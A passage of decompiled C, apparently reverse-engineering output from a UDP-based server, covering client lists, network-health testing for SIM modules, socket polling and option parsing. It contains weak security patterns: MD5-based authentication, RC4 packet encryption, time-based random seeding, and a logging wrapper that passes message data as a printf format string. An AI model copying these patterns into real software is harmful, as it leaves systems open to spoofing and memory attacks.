        if ((iVar1 != 0) && (*(int *)(iVar1 + 0x5c) == 0)) {
          cli_expiry(iVar1);
        }
      }
    }
    else {
      for (local_18 = datalist_first(param_1[1]); local_18 != 0; local_18 = datalist_next(local_18))
      {
        iVar1 = datalist_itdata(local_18);
        if ((iVar1 != 0) && (*(int *)(iVar1 + 0x5c) != 0)) {
          cli_expiry(iVar1);
        }
      }
      for (local_18 = datalist_first(param_1[2]); local_18 != 0; local_18 = datalist_next(local_18))
      {
        iVar1 = datalist_itdata(local_18);
        if ((iVar1 != 0) && (*(int *)(iVar1 + 0x5c) != 0)) {
          cli_expiry(iVar1);
        }
      }
    }
    local_2c = 0;
  }
  return local_2c;
}



/* FUNCTION get_cli_by_id @ 0805f020 */

int get_cli_by_id(int param_1,char param_2,int param_3)

{
  int iVar1;
  undefined4 local_20;
  int local_10;
  
  if (param_2 == '\x01') {
    local_20 = *(undefined4 *)(param_1 + 4);
  }
  else {
    local_20 = *(undefined4 *)(param_1 + 8);
  }
  local_10 = datalist_first(local_20);
  while( true ) {
    if (local_10 == 0) {
      return 0;
    }
    iVar1 = datalist_itdata(local_10);
    if ((iVar1 != 0) && (*(int *)(iVar1 + 0x28) == param_3)) break;
    local_10 = datalist_next(local_10);
  }
  return iVar1;
}



/* FUNCTION handle_network_checking_ack @ 0805f0a4 */

void handle_network_checking_ack
               (int param_1,int param_2,undefined4 param_3,char param_4,uint param_5,int param_6)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 local_30;
  timeval local_20;
  int local_18;
  int *local_10;
  
  local_18 = 0;
  if ((param_2 == 0) && (param_1 != 0)) {
    if (param_4 == '\x01') {
      local_30 = *(undefined4 *)(param_1 + 4);
    }
    else {
      local_30 = *(undefined4 *)(param_1 + 8);
    }
    local_18 = search_exist_id(local_30,param_3);
  }
  else if (param_2 != 0) {
    local_18 = param_2;
  }
  if (local_18 != 0) {
    iVar2 = md5cmp(*(undefined4 *)(local_18 + 0x54),param_6);
    if (iVar2 == 0) {
      local_10 = (int *)(param_6 + 0x20);
      gettimeofday(&local_20,(__timezone_ptr_t)0x0);
      iVar2 = *local_10;
      iVar1 = local_10[1];
      iVar3 = local_18 + 0xb4;
      *(int *)(local_18 + 0xb8) = *(int *)(local_18 + 0xb8) + 1;
      if (param_5 < 0x1e) {
        *(int *)(param_5 * 0xc + iVar3 + 0x14) = *(int *)(param_5 * 0xc + iVar3 + 0x14) + 1;
        *(__time_t *)(param_5 * 0xc + iVar3 + 0x1c) =
             (local_20.tv_sec - iVar2) * 1000000 + (local_20.tv_usec - iVar1);
        if (1 < *(int *)(param_5 * 0xc + iVar3 + 0x14)) {
          *(int *)(local_18 + 0xc4) = *(int *)(local_18 + 0xc4) + 1;
        }
      }
      else {
        *(int *)(local_18 + 0xc0) = *(int *)(local_18 + 0xc0) + 1;
      }
    }
  }
  return;
}



/* FUNCTION network_health_report @ 0805f214 */

undefined4 network_health_report(int param_1,int param_2)

{
  char *local_28;
  undefined4 local_24;
  uint local_1c;
  int local_18;
  int local_14;
  
  if (*(int *)(param_2 + 0xbc) < 0x1e) {
    local_24 = 0;
  }
  else {
    local_1c = 0;
    local_14 = 0;
    for (local_18 = 0; local_18 < 0x1e; local_18 = local_18 + 1) {
      if (*(int *)(local_18 * 0xc + param_2 + 200) == 0) {
        local_1c = local_1c + 1;
      }
      else {
        local_14 = local_14 + *(int *)(local_18 * 0xc + param_2 + 0xd0);
      }
    }
    if ((int)local_1c < 0x1e) {
      local_14 = local_14 / (int)(0x1e - local_1c);
    }
    send_dev_nettest_result
              (*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(param_2 + 0x28),
               *(undefined1 *)(param_2 + 0x32),*(uint *)(param_2 + 0xbc) & 0xff,
               *(uint *)(param_2 + 0xb8) & 0xff,local_1c & 0xff,*(uint *)(param_2 + 0xc0) & 0xff,
               *(uint *)(param_2 + 0xc4) & 0xff,local_14);
    if (*(char *)(param_2 + 0x32) == '\x02') {
      local_28 = "Module";
    }
    else {
      local_28 = "SIM";
    }
    dlog(0,"network_health_report","udptest.c",0x52,
         "cli%d %s send=%d recv=%d lost=%d bad=%d dup=%d delay=%d",*(undefined4 *)(param_2 + 0x28),
         local_28,*(undefined4 *)(param_2 + 0xbc),*(undefined4 *)(param_2 + 0xb8),local_1c,
         *(undefined4 *)(param_2 + 0xc0),*(undefined4 *)(param_2 + 0xc4),local_14);
    *(undefined4 *)(param_2 + 0xbc) = 0;
    local_24 = 1;
  }
  return local_24;
}



/* FUNCTION network_checking @ 0805f40d */

void network_checking(undefined4 *param_1)

{
  size_t sVar1;
  int iVar2;
  ssize_t sVar3;
  undefined4 local_10c;
  undefined4 local_108;
  undefined4 local_104;
  undefined4 local_100;
  uchar local_ec [64];
  __suseconds_t local_ac;
  __time_t local_a8;
  undefined2 local_a4;
  undefined2 local_a2;
  __time_t local_a0;
  __suseconds_t local_9c;
  undefined2 local_98;
  undefined2 local_96;
  undefined4 local_94;
  undefined4 local_90;
  undefined4 local_8c;
  undefined4 local_88;
  undefined4 local_84;
  timeval local_20;
  undefined4 local_18;
  size_t local_14;
  size_t local_10;
  
  memset(&local_a0,0,0x80);
  local_a8 = 0x43215678;
  local_a2 = 100;
  local_a4 = 2;
  local_ac = param_1[10];
  local_14 = snprintf((char *)local_ec,0x40,"%s%d%x",(char *)param_1[0x15],param_1[0x2f],param_1[10]
                     );
  MD5(local_ec,local_14,(uchar *)&local_10c);
  local_a0 = local_a8;
  local_9c = local_ac;
  local_98 = local_a2;
  local_96 = local_a4;
  local_94 = param_1[0x2f];
  local_90 = local_10c;
  local_8c = local_108;
  local_88 = local_104;
  local_84 = local_100;
  local_10 = 0x20;
  gettimeofday(&local_20,(__timezone_ptr_t)0x0);
  sVar1 = local_10;
  *(__time_t *)((int)&local_a0 + local_10) = local_20.tv_sec;
  *(__suseconds_t *)((int)&local_9c + sVar1) = local_20.tv_usec;
  local_10 = local_10 + 8;
  stop_timer(param_1[0x2d]);
  local_18 = *param_1;
  iVar2 = network_health_report(local_18,param_1);
  if (iVar2 == 0) {
    if (param_1[0x17] != 0) {
      rc4_crypt(&local_a0,local_10,param_1[0x17]);
    }
    sVar3 = sendto(param_1[0xf],&local_a0,local_10,0x40,(sockaddr *)(param_1 + 0x10),param_1[0x14]);
    if (sVar3 < 0) {
      logsyserr(0,"network_checking","udptest.c",0x6b);
    }
    param_1[0x2f] = param_1[0x2f] + 1;
    start_timer(param_1[0x2d],0xffffffff);
  }
  return;
}



/* FUNCTION start_network_checking @ 0805f67e */

void start_network_checking(int param_1)

{
  udptest_init(param_1 + 0xb4,param_1);
  network_checking(param_1);
  return;
}



/* FUNCTION udptest_init @ 0805f6a8 */

void udptest_init(int *param_1,undefined4 param_2)

{
  int iVar1;
  
  if (*param_1 == 0) {
    iVar1 = _create_timer(200,param_2,network_checking,"network_checking");
    *param_1 = iVar1;
  }
  iVar1 = *param_1;
  memset(param_1,0,0x17c);
  *param_1 = iVar1;
  return;
}



/* FUNCTION md5cmp @ 0805f714 */

undefined4 md5cmp(char *param_1,int param_2)

{
  int iVar1;
  byte *pbVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  undefined4 local_80;
  byte local_7c [32];
  uchar local_5c [64];
  uint local_1c;
  int local_18;
  byte *local_14;
  size_t local_10;
  
  local_1c = *(uint *)(param_2 + 4);
  local_18 = *(int *)(param_2 + 0xcU);
  uVar3 = (int *)0xfffffffb < (int *)(param_2 + 0xcU);
  local_14 = (byte *)(param_2 + 0x10);
  uVar4 = local_14 == (byte *)0x0;
  local_10 = snprintf((char *)local_5c,0x40,"%s%d%x",param_1,local_18,local_1c);
  MD5(local_5c,local_10,local_7c);
  iVar1 = 0x10;
  pbVar2 = local_7c;
  do {
    if (iVar1 == 0) break;
    iVar1 = iVar1 + -1;
    uVar3 = *pbVar2 < *local_14;
    uVar4 = *pbVar2 == *local_14;
    pbVar2 = pbVar2 + 1;
    local_14 = local_14 + 1;
  } while ((bool)uVar4);
  if ((!(bool)uVar3 && !(bool)uVar4) == (bool)uVar3) {
    local_80 = 0;
  }
  else {
    local_80 = 0xffffffff;
  }
  return local_80;
}



/* FUNCTION syslog @ 0805f7e8 */

void syslog(int __pri,char *__fmt,...)

{
  char local_34 [32];
  time_t local_14;
  char **local_10;
  FILE *local_c;
  tm *local_8;
  
  local_14 = time((time_t *)0x0);
  local_8 = localtime(&local_14);
  sprintf(local_34,"log%04d%02d%02d",local_8->tm_year,local_8->tm_mon + 1,local_8->tm_mday);
  local_c = fopen(local_34,"a+t");
  local_10 = &__fmt;
  vfprintf(local_c,(char *)__pri,local_10);
  fclose(local_c);
  index_3141 = index_3141 + 1;
  return;
}



/* FUNCTION write_log @ 0805f88e */

void write_log(int param_1,int param_2)

{
  char *__fmt;
  time_t local_94;
  char local_90 [128];
  tm *local_10;
  
  memset(local_90,0,0x80);
  local_94 = time((time_t *)0x0);
  local_10 = localtime(&local_94);
  __fmt = "SIM%d call_time=%d %02d-%02d %02d:%02d:%02d\n";
  sprintf(local_90,"SIM%d call_time=%d %02d-%02d %02d:%02d:%02d\n",param_1,param_2,
          local_10->tm_mon + 1,local_10->tm_mday,local_10->tm_hour,local_10->tm_min,local_10->tm_sec
         );
  syslog((int)local_90,__fmt);
  return;
}



/* FUNCTION svr_write_syslog @ 0805f94b */

void svr_write_syslog(char *param_1,undefined1 param_2)

{
  char cVar1;
  uint uVar2;
  char *__fmt;
  char *pcVar3;
  undefined4 local_21c;
  char local_218 [512];
  undefined1 *local_18;
  tm *local_14;
  
  memset(local_218,0,0x200);
  local_21c = time((time_t *)0x0);
  local_14 = localtime(&local_21c);
  snprintf(local_218,0x1ff,"%02d-%02d %02d:%02d:%02d,",local_14->tm_mon + 1,local_14->tm_mday,
           local_14->tm_hour,local_14->tm_min,local_14->tm_sec);
  local_18 = &param_2;
  uVar2 = 0xffffffff;
  pcVar3 = local_218;
  do {
    if (uVar2 == 0) break;
    uVar2 = uVar2 - 1;
    cVar1 = *pcVar3;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 != '\0');
  __fmt = (char *)(0x1ff - (~uVar2 - 1));
  uVar2 = 0xffffffff;
  pcVar3 = local_218;
  do {
    if (uVar2 == 0) break;
    uVar2 = uVar2 - 1;
    cVar1 = *pcVar3;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 != '\0');
  vsnprintf(local_218 + (~uVar2 - 1),(size_t)__fmt,param_1,local_18);
  uVar2 = 0xffffffff;
  pcVar3 = local_218;
  do {
    if (uVar2 == 0) break;
    uVar2 = uVar2 - 1;
    cVar1 = *pcVar3;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 != '\0');
  local_218[~uVar2 - 1] = '\n';
  syslog((int)local_218,__fmt);
  return;
}



/* FUNCTION search_exist_id @ 0805faaf */

int search_exist_id(undefined4 param_1,int param_2)

{
  int iVar1;
  int local_c;
  
  local_c = datalist_first(param_1);
  while( true ) {
    if (local_c == 0) {
      return 0;
    }
    iVar1 = datalist_itdata(local_c);
    if ((iVar1 != 0) && (*(int *)(iVar1 + 0x28) == param_2)) break;
    local_c = datalist_next(local_c);
  }
  return iVar1;
}



/* FUNCTION have_same_sock @ 0805fb0c */

undefined4 have_same_sock(undefined4 param_1,int param_2)

{
  int iVar1;
  int local_c;
  
  local_c = datalist_first(param_1);
  while( true ) {
    if (local_c == 0) {
      return 0;
    }
    iVar1 = datalist_itdata(local_c);
    if (((iVar1 != 0) && (iVar1 != param_2)) && (*(int *)(iVar1 + 0x3c) == *(int *)(param_2 + 0x3c))
       ) break;
    local_c = datalist_next(local_c);
  }
  return 1;
}



/* FUNCTION machine_release @ 0805fb77 */

void machine_release(int param_1,int param_2)

{
  int iVar1;
  int local_10;
  
  if (0 < param_2) {
    for (local_10 = datalist_first(*(undefined4 *)(param_1 + 8)); local_10 != 0;
        local_10 = datalist_next(local_10)) {
      iVar1 = datalist_itdata(local_10);
      if ((iVar1 != 0) && (*(int *)(iVar1 + 0x3c) == param_2)) {
        cli_expiry(iVar1);
      }
    }
    for (local_10 = datalist_first(*(undefined4 *)(param_1 + 4)); local_10 != 0;
        local_10 = datalist_next(local_10)) {
      iVar1 = datalist_itdata(local_10);
      if ((iVar1 != 0) && (*(int *)(iVar1 + 0x3c) == param_2)) {
        cli_expiry(iVar1);
      }
    }
  }
  return;
}



/* FUNCTION find_registered_sock @ 0805fc2c */

int find_registered_sock(int param_1,int param_2,int param_3)

{
  int local_8;
  
  local_8 = 0;
  while( true ) {
    if (pfd_count <= local_8) {
      return -1;
    }
    if (((*(int *)(local_8 * 8 + pfd_list) == param_1) &&
        (*(int *)(local_8 * 8 + pfd_call_backs) == param_2)) &&
       (*(int *)(local_8 * 8 + pfd_call_backs + 4) == param_3)) break;
    local_8 = local_8 + 1;
  }
  return local_8;
}



/* FUNCTION unregister_object @ 0805fca3 */

void unregister_object(int param_1)

{
  int local_8;
  
  for (local_8 = 0; local_8 < pfd_count; local_8 = local_8 + 1) {
    if (*(int *)(local_8 * 8 + pfd_call_backs) == param_1) {
      *(undefined4 *)(local_8 * 8 + pfd_list) = 0xffffffff;
      *(undefined2 *)(local_8 * 8 + pfd_list + 4) = 0;
      pfd_defrag = pfd_defrag + 1;
    }
  }
  scheduler_delete_all(&__app_thread_scheduler,param_1);
  return;
}



/* FUNCTION unregister_sock @ 0805fd25 */

void unregister_sock(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  
  iVar1 = find_registered_sock(param_1,param_2,param_3);
  if (-1 < iVar1) {
    *(undefined4 *)(iVar1 * 8 + pfd_list) = 0xffffffff;
    *(undefined2 *)(iVar1 * 8 + pfd_list + 4) = 0;
    pfd_defrag = pfd_defrag + 1;
  }
  return;
}



/* FUNCTION register_sock @ 0805fd88 */

int register_sock(undefined4 param_1,undefined2 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  void *pvVar2;
  
  iVar1 = find_registered_sock(param_1,param_3,param_4);
  if (-1 < iVar1) {
    *(undefined2 *)((int)pfd_list + iVar1 * 8 + 4) = param_2;
    return iVar1;
  }
  if (pfd_size < pfd_count + 1) {
    iVar1 = pfd_size + 0x10;
    pvVar2 = realloc(pfd_list,iVar1 * 8);
    if (pvVar2 == (void *)0x0) {
      return -1;
    }
    pfd_list = pvVar2;
    pvVar2 = realloc(pfd_call_backs,iVar1 * 8);
    if (pvVar2 == (void *)0x0) {
      return -1;
    }
    pfd_size = iVar1;
    pfd_call_backs = pvVar2;
  }
  *(undefined4 *)(pfd_count * 8 + (int)pfd_list) = param_1;
  *(undefined2 *)((int)pfd_list + pfd_count * 8 + 4) = param_2;
  *(undefined4 *)(pfd_count * 8 + (int)pfd_call_backs) = param_3;
  *(undefined4 *)((int)pfd_call_backs + pfd_count * 8 + 4) = param_4;
  pfd_count = pfd_count + 1;
  return pfd_count;
}



/* FUNCTION pfd_defragment @ 0805fed4 */

void pfd_defragment(void)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  int local_c;
  int local_8;
  
  local_8 = 0;
  local_c = 0;
  do {
    if (pfd_count <= local_c) {
LAB_0805ff9a:
      for (; local_c < pfd_count; local_c = local_c + 1) {
        if (*(int *)(local_c * 8 + pfd_list) != -1) {
          puVar1 = (undefined4 *)(local_8 * 8 + pfd_list);
          puVar2 = (undefined4 *)(local_c * 8 + pfd_list);
          uVar3 = puVar2[1];
          *puVar1 = *puVar2;
          puVar1[1] = uVar3;
          puVar1 = (undefined4 *)(local_8 * 8 + pfd_call_backs);
          puVar2 = (undefined4 *)(local_c * 8 + pfd_call_backs);
          uVar3 = puVar2[1];
          *puVar1 = *puVar2;
          puVar1[1] = uVar3;
          local_8 = local_8 + 1;
        }
      }
      pfd_defrag = 0;
      pfd_count = local_8;
      return;
    }
    if (*(int *)(local_c * 8 + pfd_list) == -1) {
      local_8 = local_c;
      local_c = local_c + 1;
      goto LAB_0805ff9a;
    }
    local_c = local_c + 1;
  } while( true );
}



/* FUNCTION sigio_handler @ 0805ffb8 */

void sigio_handler(void)

{
  signal(0xd,sigio_handler);
  dlog(0,"sigio_handler","app.c",0xc9,"SIGPIPE!");
  return;
}



/* FUNCTION send_debug_message @ 08060000 */

void send_debug_message(void *param_1,size_t param_2)

{
  if (debug_server_addr != (sockaddr *)0x0) {
    dlog(0,"send_debug_message","app.c",0xd7,"sending info to debug server...");
    sendto(debug_sock,param_1,param_2,0,debug_server_addr,debug_server_addrlen);
  }
  return;
}



/* FUNCTION dump_call_stack @ 08060079 */

void dump_call_stack(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  void *param4;
  int iVar1;
  char *param3;
  int iVar2;
  int local_20;
  size_t local_1c;
  
  ptr_4709._0_4_ = param_3;
  iVar1 = __btrace_from(param_1,param_2,0x806d2c4,0xff);
  if (-1 < iVar1) {
    local_1c = 0;
    for (local_20 = 0; local_20 < iVar1; local_20 = local_20 + 1) {
      param4 = *(void **)(ptr_4709 + local_20 * 4);
      param3 = (char *)addr_to_name(*(undefined4 *)(ptr_4709 + local_20 * 4));
      iVar2 = sprintf(buf_4710 + local_1c,"%d: %s:[%p]\n",local_20,param3,param4);
      local_1c = local_1c + iVar2;
    }
    send_debug_message(buf_4710,local_1c);
    write(0,buf_4710,local_1c);
    fsync(0);
    close(0);
  }
  return;
}



/* FUNCTION init_random_seed @ 0806016c */

void init_random_seed(void)

{
  ssize_t sVar1;
  uint uVar2;
  uint local_1c;
  timeval local_18;
  int local_10;
  uint local_c;
  char *local_8;
  
  local_c = 0;
  gettimeofday(&local_18,(__timezone_ptr_t)0x0);
  local_c = local_c ^ local_18.tv_sec ^ local_18.tv_usec;
  local_10 = open("/dev/audio",0x800);
  if (-1 < local_10) {
    sVar1 = read(local_10,&local_1c,4);
    if (0 < sVar1) {
      local_c = local_c ^ local_1c;
    }
    close(local_10);
  }
  local_8 = getenv("USERNAME");
  if (local_8 == (char *)0x0) {
    local_8 = getenv("USER");
    if (local_8 == (char *)0x0) goto LAB_0806022a;
  }
  uVar2 = r5_hash(local_8,0xffffffff);
  local_c = local_c ^ uVar2;
LAB_0806022a:
  srand(local_c);
  return;
}



/* FUNCTION app_atexit @ 08060237 */

void app_atexit(void)

{
  int local_8;
  
  dlog(0,"app_atexit","app.c",0x17d,"exiting ...");
  flush_log_msg();
  for (local_8 = 0; local_8 < 0x100; local_8 = local_8 + 1) {
    fsync(local_8);
    close(local_8);
  }
  return;
}



/* FUNCTION app_init @ 0806029c */

undefined4 app_init(undefined4 param_1,undefined4 param_2,int param_3,undefined4 param_4)

{
  int iVar1;
  
  if (param_3 != 0) {
    iVar1 = parse_args(param_1,param_2,param_3);
    if (iVar1 < 0) {
                    /* WARNING: Subroutine does not return */
      exit(-1);
    }
    load_config_file(param_3,param_4);
    load_env(param_3);
  }
  scheduler_init(&__app_thread_scheduler);
  signal(0xd,sigio_handler);
  atexit(app_atexit);
  return 0;
}



/* FUNCTION dispatch_sock_events @ 08060321 */

void dispatch_sock_events(int param_1)

{
  int iVar1;
  int local_10;
  uint local_c;
  
  local_10 = 0;
  while ((local_10 < pfd_count && (param_1 != 0))) {
    if ((*(short *)(local_10 * 8 + pfd_list + 6) != 0) && (-1 < *(int *)(local_10 * 8 + pfd_list)))
    {
      local_c = 0;
      if (((*(ushort *)(local_10 * 8 + pfd_list + 6) & 1) != 0) ||
         ((*(ushort *)(local_10 * 8 + pfd_list + 6) & 2) != 0)) {
        local_c = 1;
      }
      if ((*(ushort *)(local_10 * 8 + pfd_list + 6) & 4) != 0) {
        local_c = local_c | 4;
      }
      if ((*(ushort *)(local_10 * 8 + pfd_list + 6) & 0xfff8) != 0) {
        local_c = local_c | 8;
        dlog(0,"dispatch_sock_events","app.c",0x1d4,"error: %d",
             *(undefined4 *)(local_10 * 8 + pfd_list));
      }
      iVar1 = log_function_enter(*(undefined4 *)(local_10 * 8 + pfd_call_backs + 4));
      if (iVar1 != 0) {
        (**(code **)(local_10 * 8 + pfd_call_backs + 4))
                  (*(undefined4 *)(local_10 * 8 + pfd_call_backs),local_c,
                   *(undefined4 *)(local_10 * 8 + pfd_list));
      }
      log_function_exit(*(undefined4 *)(local_10 * 8 + pfd_call_backs + 4));
      *(undefined2 *)(local_10 * 8 + pfd_list + 6) = 0;
      param_1 = param_1 + -1;
    }
    local_10 = local_10 + 1;
  }
  return;
}



/* FUNCTION app_run @ 080604e9 */

uint app_run(void)

{
  int iVar1;
  int local_8;
  
  while (quit_flag == 0) {
    if (pfd_defrag != 0) {
      pfd_defragment();
    }
    iVar1 = poll(pfd_list,pfd_count,0);
    if (0 < iVar1) {
      dispatch_sock_events(iVar1);
    }
    if (iVar1 < 0) {
      logsyserr(0,"app_run","app.c",0x1ea);
    }
    iVar1 = timer_check_timeout();
    if (pfd_defrag != 0) {
      pfd_defragment();
    }
    iVar1 = poll(pfd_list,pfd_count,iVar1);
    if (0 < iVar1) {
      dispatch_sock_events(iVar1);
    }
    if (iVar1 < 0) {
      logsyserr(0,"app_run","app.c",500);
    }
  }
  for (local_8 = 0; local_8 < 1000; local_8 = local_8 + 1) {
    timer_check_timeout();
  }
  return quit_flag & 0xffff;
}



/* FUNCTION _app_schedule @ 08060607 */

void _app_schedule(void)

{
  int iVar1;
  
  if (pfd_defrag != 0) {
    pfd_defragment();
  }
  iVar1 = poll(pfd_list,pfd_count,0);
  if (0 < iVar1) {
    dispatch_sock_events(iVar1);
  }
  timer_check_timeout();
  return;
}



/* FUNCTION app_quit @ 08060655 */

void app_quit(ushort param_1)

{
  quit_flag = param_1 | 0xff0000;
  return;
}



/* FUNCTION find_option @ 08060668 */

int * find_option(int *param_1,char *param_2,size_t param_3)

{
  char cVar1;
  int iVar2;
  uint uVar3;
  char *pcVar4;
  int *local_c;
  
  do {
    if (*param_1 == 0) {
      if (param_2 == (char *)0x0) {
        local_c = param_1;
      }
      else {
        local_c = (int *)0x0;
      }
      return local_c;
    }
    if ((int)param_3 < 1) {
      if ((param_2 != (char *)0x0) && (iVar2 = strcmp((char *)*param_1,param_2), iVar2 == 0)) {
        return param_1;
      }
    }
    else {
      uVar3 = 0xffffffff;
      pcVar4 = (char *)*param_1;
      do {
        if (uVar3 == 0) break;
        uVar3 = uVar3 - 1;
        cVar1 = *pcVar4;
        pcVar4 = pcVar4 + 1;
      } while (cVar1 != '\0');
      if ((~uVar3 - 1 == param_3) && (iVar2 = strncmp((char *)*param_1,param_2,param_3), iVar2 == 0)
         ) {
        return param_1;
      }
    }
    param_1 = param_1 + 5;
  } while( true );
}



/* FUNCTION find_option_short @ 08060719 */

int * find_option_short(int *param_1,char param_2)

{
  while( true ) {
    if (*param_1 == 0) {
      return (int *)0x0;
    }
    if ((char)param_1[1] == param_2) break;
    param_1 = param_1 + 5;
  }
  return param_1;
}



/* FUNCTION find_optent @ 08060754 */

int * find_optent(char *param_1)

{
  int iVar1;
  int *local_8;
  
  local_8 = app_optlist;
  while( true ) {
    if (local_8 == (int *)0x0) {
      return (int *)0x0;
    }
    if (((char *)*local_8 == param_1) ||
       (((param_1 != (char *)0x0 && (*local_8 != 0)) &&
        (iVar1 = strcmp((char *)*local_8,param_1), iVar1 == 0)))) break;
    local_8 = (int *)local_8[5];
  }
  return local_8;
}



/* FUNCTION parse_list @ 080607b8 */

int parse_list(int param_1,int *param_2,char param_3)

{
  int local_8;
  
  for (local_8 = 0;
      (*(char *)(local_8 + param_1) != '\0' && (*(char *)(local_8 + param_1) != param_3));
      local_8 = local_8 + 1) {
  }
  if (param_2 != (int *)0x0) {
    if (*(char *)(local_8 + param_1) == param_3) {
      *param_2 = param_1 + 1 + local_8;
    }
    else {
      *param_2 = local_8 + param_1;
    }
  }
  return local_8;
}



/* FUNCTION add_value @ 08060824 */

undefined4 add_value(int param_1,char *param_2,int param_3)

{
  char cVar1;
  char *pcVar2;
  uint uVar3;
  int iVar4;
  char *pcVar5;
  undefined4 local_20;
  void *local_18;
  uint local_10;
  
  local_18 = *(void **)(param_1 + 0xc);
  local_10 = 0;
  if (*(int *)(param_1 + 0xc) == 0) {
    local_18 = malloc(0x10);
    if (local_18 == (void *)0x0) {
      return 0xffffffff;
    }
    *(void **)(param_1 + 0xc) = local_18;
  }
  else {
    for (; *(int *)(local_10 * 4 + (int)local_18) != 0; local_10 = local_10 + 1) {
    }
    if ((local_10 & 3) == 0) {
      local_18 = realloc(local_18,local_10 * 4 + 0x10);
      if (local_18 == (void *)0x0) {
        return 0xffffffff;
      }
      *(void **)(param_1 + 0xc) = local_18;
    }
  }
  if (param_3 < 1) {
    uVar3 = 0xffffffff;
    pcVar2 = param_2;
    do {
      if (uVar3 == 0) break;
      uVar3 = uVar3 - 1;
      cVar1 = *pcVar2;
      pcVar2 = pcVar2 + 1;
    } while (cVar1 != '\0');
    param_3 = ~uVar3 - 1;
  }
  pcVar2 = malloc(param_3 + 1);
  if (pcVar2 == (char *)0x0) {
    local_20 = 0xffffffff;
  }
  else {
    pcVar5 = pcVar2;
    for (iVar4 = param_3; iVar4 != 0; iVar4 = iVar4 + -1) {
      *pcVar5 = *param_2;
      param_2 = param_2 + 1;
      pcVar5 = pcVar5 + 1;
    }
    pcVar2[param_3] = '\0';
    *(char **)(local_10 * 4 + (int)local_18) = pcVar2;
    *(undefined4 *)((local_10 + 1) * 4 + (int)local_18) = 0;
    local_20 = 0;
  }
  return local_20;
}



/* FUNCTION add_long_vector @ 08060958 */

undefined4 add_long_vector(int param_1,char *param_2,int param_3)

{
  uint *puVar1;
  char cVar2;
  ushort **ppuVar3;
  uint uVar4;
  int iVar5;
  char *pcVar6;
  undefined4 local_34;
  char *local_30;
  char local_2c [20];
  uint *local_18;
  uint local_14;
  
  local_18 = *(uint **)(param_1 + 0x10);
  if (*(int *)(param_1 + 0x10) == 0) {
    local_18 = malloc(0x10);
    if (local_18 == (uint *)0x0) {
      return 0xffffffff;
    }
    local_14 = 0;
    *(uint **)(param_1 + 0x10) = local_18;
  }
  else {
    local_14 = *local_18;
    if ((local_14 & 3) == 0) {
      local_18 = realloc(local_18,local_14 * 4 + 0x10);
      if (local_18 == (uint *)0x0) {
        return 0xffffffff;
      }
      *(uint **)(param_1 + 0x10) = local_18;
    }
  }
  while (ppuVar3 = __ctype_b_loc(), ((*ppuVar3)[*param_2] & 0x2000) != 0) {
    param_2 = param_2 + 1;
  }
  if (param_3 < 1) {
    uVar4 = 0xffffffff;
    pcVar6 = param_2;
    do {
      if (uVar4 == 0) break;
      uVar4 = uVar4 - 1;
      cVar2 = *pcVar6;
      pcVar6 = pcVar6 + 1;
    } while (cVar2 != '\0');
    param_3 = ~uVar4 - 1;
  }
  while (ppuVar3 = __ctype_b_loc(), ((*ppuVar3)[param_2[param_3 + -1]] & 0x2000) != 0) {
    param_3 = param_3 + -1;
  }
  if ((param_3 == 0) || (0x13 < param_3)) {
    local_34 = 0xffffffff;
  }
  else {
    pcVar6 = local_2c;
    for (iVar5 = param_3; iVar5 != 0; iVar5 = iVar5 + -1) {
      *pcVar6 = *param_2;
      param_2 = param_2 + 1;
      pcVar6 = pcVar6 + 1;
    }
    local_2c[param_3] = '\0';
    puVar1 = local_18 + local_14 + 1;
    uVar4 = strtol(local_2c,&local_30,0);
    *puVar1 = uVar4;
    if ((local_2c == local_30) || (*local_30 != '\0')) {
      local_34 = 0xffffffff;
    }
    else {
      *local_18 = local_14 + 1;
      local_34 = 0;
    }
  }
  return local_34;
}



/* FUNCTION set_value @ 08060b05 */

undefined4 set_value(int param_1,char *param_2)

{
  char *pcVar1;
  
  if (*(int *)(param_1 + 0xc) != 0) {
    free(*(void **)(param_1 + 0xc));
  }
  pcVar1 = strdup(param_2);
  *(char **)(param_1 + 0xc) = pcVar1;
  return 0;
}



/* FUNCTION set_long_vector @ 08060b3d */

undefined4 set_long_vector(int param_1,undefined4 param_2)

{
  void *pvVar1;
  
  if (*(int *)(param_1 + 0x10) == 0) {
    pvVar1 = malloc(4);
    *(void **)(param_1 + 0x10) = pvVar1;
  }
  **(undefined4 **)(param_1 + 0x10) = param_2;
  return 0;
}



/* FUNCTION inc_vector @ 08060b79 */

undefined4 inc_vector(int param_1)

{
  void *pvVar1;
  
  if (*(int *)(param_1 + 0x10) == 0) {
    pvVar1 = malloc(4);
    *(void **)(param_1 + 0x10) = pvVar1;
  }
  **(int **)(param_1 + 0x10) = **(int **)(param_1 + 0x10) + 1;
  return 0;
}



/* FUNCTION setopt_arg @ 08060bba */

undefined4 setopt_arg(int *param_1,char *param_2)

{
  char *pcVar1;
  int iVar2;
  char *local_20;
  char *local_1c;
  char *local_18;
  undefined4 *local_14;
  undefined4 local_10;
  undefined4 local_c;
  long local_8;
  
  local_14 = (undefined4 *)find_optent(*param_1);
  if (local_14 == (undefined4 *)0x0) {
    local_14 = malloc(0x18);
    *local_14 = 0;
    local_14[1] = 0;
    local_14[2] = 0;
    local_14[3] = 0;
    local_14[4] = 0;
    local_14[5] = 0;
    if (*param_1 != 0) {
      pcVar1 = strdup((char *)*param_1);
      *local_14 = pcVar1;
    }
    local_14[1] = param_1[3];
    local_14[5] = app_optlist;
    app_optlist = local_14;
  }
  if ((param_1[3] & 0x80U) == 0) {
    if (param_1[3] == 0) {
      set_value(local_14,&DAT_0806aeb8);
    }
    else if (param_1[3] == 2) {
      local_8 = strtol(param_2,&local_20,0);
      if ((local_20 == param_2) || (*local_20 != '\0')) {
        return 0xffffffff;
      }
      iVar2 = set_value(local_14,param_2);
      if (iVar2 < 0) {
        return 0xffffffff;
      }
      iVar2 = set_long_vector(local_14,local_8);
      if (iVar2 < 0) {
        return 0xffffffff;
      }
    }
    else {
      iVar2 = set_value(local_14,param_2);
      if (iVar2 < 0) {
        return 0xffffffff;
      }
    }
  }
